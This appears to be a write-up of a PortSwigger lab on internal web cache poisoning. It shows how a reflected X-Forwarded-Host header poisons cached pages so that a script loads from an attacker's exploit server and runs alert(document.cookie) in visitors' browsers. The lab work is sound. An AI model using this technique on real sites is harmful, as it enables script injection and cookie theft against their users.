---
title: "Internal Cache Poisoning | PortSwigger"
description: >-
  Internal Cache Poisoning notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: face-woozy
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Internal Cache Poisoning

### Internal Cache Poisoning

{% embed URL="https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-internal" %}

This lab is vulnerable to poisoning of the web cache and uses several cache layers. /
A user regularly visits the home page of the site with Chrome.

The goal is to poison the **internal cache** so that the home page runs `alert(document.cookie)` in the victim's browser.

**Initial analysis**

We intercept the request to the root (`/`) and analyze with **Param Miner**

<figure><img src="../../.gitbook/assets/{45C86D99-CFCA-426B-A21B-D50AB40AE16B}.png" alt=""><figcaption></figcaption></figure>

**Behavior Observation**

When we add the following header to the query:

<figure><img src="../../.gitbook/assets/{9F7F7EF1-D66D-4743-843C-4CC01D08724A}.png" alt=""><figcaption></figcaption></figure>

We note that the server response reflects this value.

```http
X-Forwarded-Host: test.com
```

<figure><img src="../../.gitbook/assets/{A03C2EB7-E5ED-45A7-A18B-77D763D71D8E}.png" alt=""><figcaption></figcaption></figure>

However, this modification is visible only if the header is kept through internal requests.

By sending numerous requests with this header, the server ends up **caching the internal response**.

** Impact on cached content**

A script initially loaded in the form:

{% code overflow="wrap" %}
```html
<script src=
//0a3e00ba04f2869b810cbcb30088000a.web-security-academy.net/js/geolocate.js?callback=loadCountry>
</script>
```
{% endcode %}

After poisoning the cache is transformed into:

```html
<script src=
//test.com/js/geolocate.js?callback=loadCountry>
</script>
```

```javascript
<script>alert(document.cookie)</script>
```

<figure><img src="../../.gitbook/assets/{A417B41A-81DE-4C6C-BBD9-333A3983B323}.png" alt=""><figcaption></figcaption></figure>

The source of the script now depends on the value injected via `X-Forwarded-Host`.

```http
X-Forwarded-Host: exploit-0a27006104d786ef8150bbc601bd0070.exploit-server.net
```

The internal cache is poisoned with a malicious response. /
When the victim visits the home page, the browser loads the script from our server, resulting in the execution of:

```javascript
alert(document.cookie)
```
